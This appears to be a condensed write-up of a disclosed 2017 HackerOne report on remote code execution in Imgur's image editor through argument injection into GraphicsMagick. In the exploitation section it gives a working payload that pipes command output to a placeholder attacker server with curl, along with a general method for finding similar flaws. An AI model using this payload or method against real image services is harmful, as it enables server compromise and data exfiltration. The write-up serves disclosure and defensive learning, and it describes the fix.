# HackerOne #212696 - Imgur: RCE by command-line argument injection to `gm convert` (neex/Emil Lerner, 2017)
Source: https://hackerone.com/reports/212696
Scraped: 2026-11-29 | Disclosed 2017-04-26 | Weakness: Command Injection - Generic | Severity Critical (9-10) | Resolved | (referenced CVE-2016-10033 as the inspiration)

## Target type
Imgur image editor. `/edit/process?a=crop&x=&y=&w=&h=` - crop/resize passes dimensions into a server-side GraphicsMagick command (`gm convert`).

## Recon signal
Hunting for CVE-2016-10033-like bugs (ImageTragick era). Noticed the `y` parameter's handling: special shell chars (`|`, `$`, etc.) ARE escaped, but the SPACE character is NOT -> you can't inject a new command but you CAN inject new command-line ARGUMENTS. Classic signature of `escapeshellcmd` (or custom filtering) which neutralizes command separators but not spaces.

## Root cause
User input (`y`) concatenated into a shell command for an image tool, filtered with escapeshellcmd (blocks command injection, allows argument injection). The executed binary = GraphicsMagick `gm convert`.

## Exploitation (argument injection -> RCE via -write pipe)
1. Confirm the tool: appended ` -rotate 90` to `y` -> image rotated (so it's ImageMagick/GraphicsMagick). More tries -> GraphicsMagick `gm convert`.
2. GraphicsMagick's `-write` option supports perl-style filenames starting with `|` (pipe), where the rest of the filename is a COMMAND to execute.
3. Payload in `y`: `0 -write |ps${IFS}aux|curl${IFS}http://<your-server>${IFS}-d${IFS}@-`
   - `${IFS}` supplies whitespace (since literal spaces... actually spaces ARE allowed here; `${IFS}` used to keep the URL/arg tokens together through the pipeline). The command `ps aux | curl http://<server> -d @-` runs inside Imgur and POSTs `ps aux` output to the attacker server.
   - Replace `ps aux` with any command (use `${IFS}` for spaces).

## Impact
Remote code execution on Imgur infrastructure. Critical. Fixed by replacing escapeshellcmd with escapeshellarg on individual arguments.

## Lesson / pattern
When special chars are escaped but SPACE is not, you have ARGUMENT injection (escapeshellcmd signature), not command injection. Fingerprint the wrapped binary (append a benign flag like `-rotate 90` and observe the effect), read its docs for a dangerous option: GraphicsMagick/ImageMagick `-write |cmd` (pipe filename) = RCE. Image-processing endpoints (crop/resize/convert/thumbnail) are prime. Fix = escapeshellarg per argument, or avoid the shell entirely. grep the codebase for escapeshellcmd to find siblings.
